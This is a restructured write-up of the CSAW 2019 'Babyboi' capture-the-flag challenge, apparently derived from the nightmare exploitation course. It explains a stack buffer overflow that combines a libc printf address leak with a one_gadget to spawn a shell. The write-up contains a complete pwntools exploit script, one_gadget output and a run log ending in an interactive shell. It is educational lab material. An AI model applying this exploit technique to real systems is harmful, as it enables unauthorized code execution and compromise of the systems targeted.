# Csaw 2019 Babyboi

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E3DCD42AAC6C25FB`
> Repository: guyinatuxedo/nightmare
> Original path: modules/08-bof_dynamic/csaw19_babyboi/readme.md
> Source: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/08-bof_dynamic/csaw19_babyboi/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

So to exploit this, we will use the buffer overflow. We will call a oneshot gadget, which is a single ROP gadget in the libc that will call execve("/bin/sh") given the right conditions. We can find this using the one_gadget utility (https://github.com/david942j/one_gadget): So leveraging the libc infoleak with the printf statement to the libc printf (and that we know which libc version it is), we know the address space of the libc. For which onegadget to pick, I typically just do trial and error to see what conditions will work. You can actually check when it is called to see what conditions will be met however.

## Concept

So to exploit this, we will use the buffer overflow. We will call a oneshot gadget, which is a single ROP gadget in the libc that will call execve("/bin/sh") given the right conditions. We can find this using the one_gadget utility (https://github.com/david942j/one_gadget): So leveraging the libc infoleak with the printf statement to the libc printf (and that we know which libc version it is), we know the address space of the libc. For which onegadget to pick, I typically just do trial and error to see what conditions will work. You can actually check when it is called to see what conditions will be met however.

## Objective

Reproduce the documented solution for Csaw 2019 Babyboi and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploit
- Exploit (command 2)
- Are you getting a Segmentation fault?

## Tools

python, pwntools, gdb, checksec, file

## Phases

### exploitation: Exploitation

So to exploit this, we will use the buffer overflow. We will call a oneshot gadget, which is a single ROP gadget in the libc that will call execve("/bin/sh") given the right conditions. We can find this using the one_gadget utility (https://github.com/david942j/one_gadget): So leveraging the libc infoleak with the printf statement to the libc printf (and that we know which libc version it is), we know the address space of the libc. For which onegadget to pick, I typically just do trial and error

**Expected:** $    one_gadget libc-2.27.so
0x4f2c5 execve("/bin/sh", rsp+0x40, environ)
constraints:
  rcx == NULL

0x4f322 execve("/bin/sh", rsp+0x40, environ)
constraints:
  [rsp+0x40] == NULL

0x10a38c execve("/bin/sh", rsp+0x70, environ)
constraints:
  [rsp+0x70] == NULL

### exploitation: Exploit

Putting it all together, we have the following exploit. This was ran on Ubuntu 18.04: When we run the exploit:

```text
from pwn import *

# Establish the target
target = process('./baby_boi', env={"LD_PRELOAD":"./libc-2.27.so"})
libc = ELF('libc-2.27.so')
#gdb.attach(target)

print target.recvuntil("ere I am: ")

# Scan in the infoleak
leak = target.recvline()
leak = leak.strip("\n")

base = int(leak, 16) - libc.symbols['printf']

print "wooo:" + hex(base)

# Calculate oneshot gadget
oneshot = base + 0x4f322

payload = ""
payload += "0"*0x28         # Offset to oneshot gadget
payload += p64(oneshot)     # Oneshot gadget

# Send the payload
target.sendline(payload)

target.interactive()
```

### exploitation: Exploit (command 2)

Putting it all together, we have the following exploit. This was ran on Ubuntu 18.04: When we run the exploit:

```bash
python exploit.py
[+] Starting local process './baby_boi': pid 12693
[*] '/home/guyinatuxedo/Desktop/babyboi/libc-2.27.so'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
Hello!
Here I am:
wooo:0x7fe0eb22e000
[*] Switching to interactive mode
w
 21:29:32 up 57 min,  1 user,  load average: 0.17, 0.26, 0.15
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
guyinatu :0       :0               16Sep19 ?xdm?  47.39s  0.00s /usr/lib/gdm3/gdm-x-session --run-script env GNOME_SHELL_SESSION_MODE=ubuntu gnome-session --session=ubuntu
ls
baby_boi  baby_boi.c  exploit.py  libc-2.27.so    readme.md
```

### analysis: Are you getting a Segmentation fault?

Your system might not be compatible with the provided libc version, but you can still craft your own exploit for your libc version. 1. Figure out your libc path: We can see that our libc sits in /lib/libc.so.6 2. Now we can find the one_gadget for your libc version: 3. Finally replace the exploit with your libc path and the new address found through the one_gadget.

```bash
ldd ./baby_boi

  linux-vdso.so.1 =>  (0x00007fff3e1f3000)
  libc.so.6 => /lib/libc.so.6 (0x00007f621f162000)
  /lib64/ld-linux-x86-64.so.2 (0x00007f621f504000)
```

### analysis: Are you getting a Segmentation fault? (command 2)

Your system might not be compatible with the provided libc version, but you can still craft your own exploit for your libc version. 1. Figure out your libc path: We can see that our libc sits in /lib/libc.so.6 2. Now we can find the one_gadget for your libc version: 3. Finally replace the exploit with your libc path and the new address found through the one_gadget.

```bash
one_gadget /lib/libc.so.6
```

## Source

- Repository: `guyinatuxedo/nightmare`
- Path: `modules/08-bof_dynamic/csaw19_babyboi/readme.md`
- Commit: `c1d643aeade6893944fea413694dbd46f56fa197`
- URL: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/08-bof_dynamic/csaw19_babyboi/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
